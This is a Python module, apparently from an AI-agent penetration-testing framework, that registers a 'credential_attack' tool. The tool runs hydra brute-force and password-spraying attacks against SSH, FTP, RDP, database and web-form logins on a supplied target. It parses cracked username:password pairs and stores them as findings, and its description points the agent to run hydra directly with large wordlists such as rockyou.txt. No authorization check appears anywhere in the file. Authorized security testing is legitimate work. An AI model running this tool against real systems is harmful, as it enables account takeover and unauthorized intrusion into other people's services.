"""Ferramentas de ataque a credenciais (brute force / password spraying via hydra)."""

from __future__ import annotations

import os
import re
import subprocess
import tempfile
from typing import Any

from src.findings import get_store
from src.tools.registry import Tool, ToolRegistry

MAX_OUTPUT = 8000

# Linha de sucesso do hydra: "[22][ssh] host: 1.2.3.4   login: admin   password: x".
_HYDRA_LOGIN_RE = re.compile(
    r"\[(\d+)\]\[(\w+)\] host:\s*(\S+)\s+login:\s*(\S+)\s+password:\s*(\S+)"
)


def _parse_hydra(out: str) -> list[dict]:
    """Extrai as credenciais válidas da saída do hydra (lista de dicts)."""
    found: list[dict] = []
    for ln in (out or "").splitlines():
        m = _HYDRA_LOGIN_RE.search(ln)
        if m:
            found.append({
                "port": m.group(1),
                "service": m.group(2),
                "host": m.group(3),
                "login": m.group(4),
                "password": m.group(5),
            })
    return found


def _temp_list(values: str) -> str:
    """Escreve uma lista separada por vírgula num arquivo temporário; devolve o path."""
    items = [x.strip() for x in values.replace(",", "\n").split("\n") if x.strip()]
    fd, path = tempfile.mkstemp(suffix=".txt")
    with os.fdopen(fd, "w") as f:
        f.write("\n".join(items) + "\n")
    return path


def credential_attack_tool(args: dict[str, Any]) -> str:
    """Roda hydra (brute force/spraying) contra um serviço e grava as credenciais válidas."""
    target = str(args.get("target") or "").strip()
    service = str(args.get("service") or "ssh").strip()
    usernames = str(args.get("usernames") or "").strip()
    passwords = str(args.get("passwords") or "").strip()
    port = str(args.get("port") or "").strip()
    if not target:
        return "ERRO: informe 'target' (host/IP)."
    if not usernames or not passwords:
        return "ERRO: informe 'usernames' e 'passwords' (separados por vírgula, ou valor único)."

    ufile = _temp_list(usernames)
    pfile = _temp_list(passwords)
    cmd = ["hydra", "-L", ufile, "-P", pfile, "-t", "4", "-w", "10"]
    if port:
        cmd += ["-s", port]
    cmd.append(f"{service}://{target}")
    try:
        try:
            proc = subprocess.run(cmd, capture_output=True, encoding="utf-8",
                                  errors="replace", timeout=900)
        except FileNotFoundError:
            return "ERRO: comando não encontrado: hydra (instale antes de usar)."
        except subprocess.TimeoutExpired:
            return "ERRO: timeout (900s) executando hydra"
        out = (proc.stdout or "") + (proc.stderr or "")
    finally:
        for f in (ufile, pfile):
            try:
                os.remove(f)
            except OSError:
                pass

    creds = _parse_hydra(out)
    if not creds:
        return f"hydra: nenhuma credencial válida encontrada para {service}://{target}."
    store = get_store()
    recorded = 0
    for c in creds:
        fid = store.add_finding(
            c["host"] or target, f"Credencial válida: {c['login']}:{c['password']}",
            finding_type="credential", service=c["service"], severity="high",
            details=f"serviço {c['service']} porta {c['port']}", source="hydra",
        )
        if fid is not None:
            recorded += 1
    lines = [f"hydra: {len(creds)} credencial(is) válida(s) — {recorded} gravada(s) na base:"]
    for c in creds:
        lines.append(f"  - {c['login']}:{c['password']} @ {c['host']}:{c['port']} ({c['service']})")
    return "\n".join(lines)


def build_creds_tools(registry: ToolRegistry) -> None:
    registry.register(
        Tool(
            name="credential_attack",
            description=(
                "Ataque de credenciais via hydra: brute force / password spraying "
                "contra um serviço (ssh, ftp, rdp, mysql, http-post-form...). Informe "
                "'usernames' e 'passwords' separados por vírgula (ou valor único). "
                "Cada credencial válida é gravada AUTOMATICAMENTE na base como achado "
                "high. Use com listas curtas; para wordlists grandes (rockyou.txt), "
                "use run_command com hydra direto."
            ),
            parameters={
                "type": "object",
                "properties": {
                    "target": {"type": "string", "description": "Host/IP do alvo."},
                    "service": {"type": "string", "description": "Serviço (ssh, ftp, rdp, mysql, postgres...). Padrão ssh."},
                    "usernames": {"type": "string", "description": "Usuários, separados por vírgula (ou um único)."},
                    "passwords": {"type": "string", "description": "Senhas, separadas por vírgula (ou uma única)."},
                    "port": {"type": "string", "description": "Porta (opcional; default do serviço)."},
                },
                "required": ["target", "usernames", "passwords"],
            },
            target_arg="target",
            func=credential_attack_tool,
        )
    )
